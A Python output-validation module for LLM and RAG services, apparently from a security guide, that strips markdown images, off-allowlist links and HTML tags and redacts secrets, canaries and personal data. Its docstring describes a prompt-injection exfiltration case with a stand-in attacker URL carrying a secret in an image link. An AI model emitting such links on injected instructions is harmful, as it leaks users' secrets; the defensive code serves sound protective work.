"""Section 14.4, layer 5: output validation. Treat model output as untrusted input
to whatever renders or executes it (OWASP LLM05, improper output handling).

The most common exfiltration in RAG and agent systems is a markdown image: an injected
instruction makes the model emit ![](https://attacker/?q=<secret>) and the client fetches
it automatically. Links and images are allowed only to approved hosts, raw HTML is removed,
and secrets and personal data are redacted before the text leaves the service."""
from __future__ import annotations

import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*(\S+).*$", re.MULTILINE)          # [x]: https://... reference links
AUTOLINK = re.compile(r"<(https?://[^>\s]+)>")
BARE_URL = re.compile(r"(?<![(<\w])https?://[^\s)'\"<>\]]+")
HTML_TAG = re.compile(r"</?(script|iframe|img|object|embed|form|input|style|a|svg|meta|link)\b[^>]*>", re.IGNORECASE)
SECRETS = {
    "storage_key": re.compile(r"AccountKey=[A-Za-z0-9+/=]{20,}"),
    "jwt": re.compile(r"\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"),
    "private_key": re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
    "sas": re.compile(r"[?&]sig=[A-Za-z0-9%+/=]{20,}"),
}
EMAIL = re.compile(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b")
SSN = re.compile(r"\b\d{3}-\d{2}-\d{4}\b")
CARD = re.compile(r"\b\d(?:[ -]?\d){12,18}\b")


def luhn_ok(number: str) -> bool:
    digits = [int(d) for d in re.sub(r"\D", "", number)][::-1]
    return len(digits) >= 13 and sum(d if i % 2 == 0 else (d * 2 - 9 if d * 2 > 9 else d * 2)
                                     for i, d in enumerate(digits)) % 10 == 0


@dataclass
class OutputCheck:
    text: str
    findings: list[str] = field(default_factory=list)

    @property
    def blocked(self) -> bool:
        return any(f.startswith(("secret:", "canary")) for f in self.findings)


@dataclass
class OutputPolicy:
    allowed_hosts: frozenset[str]
    redact_emails: bool = True
    canaries: tuple[str, ...] = ()          # strings that must never leave (planted in prompts and test data)

    def host_ok(self, url: str) -> bool:
        parts = urlsplit(url)
        return parts.scheme == "https" and (parts.hostname or "") in self.allowed_hosts

    def check(self, text: str) -> OutputCheck:
        f: list[str] = []

        def image(m):
            f.append(f"image_removed: {urlsplit(m.group(2)).hostname}")
            return f"[image removed: {m.group(1) or 'untitled'}]"   # images never render: no auto-fetch

        def link(m):
            if self.host_ok(m.group(2)):
                return m.group(0)
            f.append(f"link_removed: {urlsplit(m.group(2)).hostname}")
            return m.group(1)

        def ref(m):
            if self.host_ok(m.group(1)):
                return m.group(0)
            f.append(f"link_removed: {urlsplit(m.group(1)).hostname}")
            return ""

        text = IMAGE.sub(image, text)
        text = LINK.sub(link, text)
        text = REF_DEF.sub(ref, text)
        text = AUTOLINK.sub(lambda m: m.group(0) if self.host_ok(m.group(1)) else
                            (f.append(f"link_removed: {urlsplit(m.group(1)).hostname}") or "[link removed]"), text)
        text = BARE_URL.sub(lambda m: m.group(0) if self.host_ok(m.group(0)) else
                            (f.append(f"url_removed: {urlsplit(m.group(0)).hostname}") or "[link removed]"), text)
        if HTML_TAG.search(text):
            f.append("html_removed")
            text = HTML_TAG.sub("", text)
        for name, rx in SECRETS.items():
            if rx.search(text):
                f.append(f"secret:{name}")
                text = rx.sub("[REDACTED]", text)
        for c in self.canaries:
            if c in text:
                f.append("canary")
                text = text.replace(c, "[REDACTED]")
        if SSN.search(text):
            f.append("pii:ssn")
            text = SSN.sub("[REDACTED-SSN]", text)
        text = CARD.sub(lambda m: (f.append("pii:card") or "[REDACTED-CARD]") if luhn_ok(m.group(0)) else m.group(0), text)
        if self.redact_emails and EMAIL.search(text):
            f.append("pii:email")
            text = EMAIL.sub("[REDACTED-EMAIL]", text)
        return OutputCheck(text, f)
